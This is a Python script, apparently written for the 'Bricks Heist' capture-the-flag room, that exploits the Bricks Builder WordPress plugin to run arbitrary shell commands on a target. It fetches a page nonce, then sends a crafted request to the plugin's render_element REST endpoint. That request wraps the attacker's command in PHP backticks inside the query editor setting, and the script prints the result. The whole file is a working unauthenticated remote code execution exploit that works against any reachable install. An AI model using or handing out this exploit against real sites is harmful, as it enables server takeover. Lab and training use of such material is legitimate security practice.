"""Executa comandos na Lab Machine da sala Bricks Heist via Bricks Builder.

Uso: python3 bricks_rce.py <IP_DA_SALA> <COMANDO>
"""

import json
import re
import subprocess
import sys


def main() -> None:
    if len(sys.argv) != 3:
        raise SystemExit("Uso: python3 bricks_rce.py <IP_DA_SALA> <COMANDO>")

    ip, command = sys.argv[1:]
    host = "bricks.thm"
    base = f"https://{host}"
    curl = ["curl", "-ksS", "--resolve", f"{host}:443:{ip}"]
    page = subprocess.check_output(curl + [base], text=True)
    match = re.search(r'"nonce":"([a-f0-9]+)"', page)
    if match is None:
        raise SystemExit("Nonce do Bricks não encontrado na página inicial")

    body = {
        "postId": "1",
        "nonce": match.group(1),
        "element": {
            "name": "container",
            "settings": {
                "hasLoop": "true",
                "query": {
                    "useQueryEditor": True,
                    "queryEditor": f"throw new Exception(`{command}`);",
                    "objectType": "post",
                },
            },
        },
    }
    raw = subprocess.check_output(
        curl
        + [
            "-H",
            "Content-Type: application/json",
            "-d",
            json.dumps(body),
            base + "/wp-json/bricks/v1/render_element",
        ],
        text=True,
    )
    response = json.loads(raw)
    print(response.get("data", {}).get("html", raw))


if __name__ == "__main__":
    main()
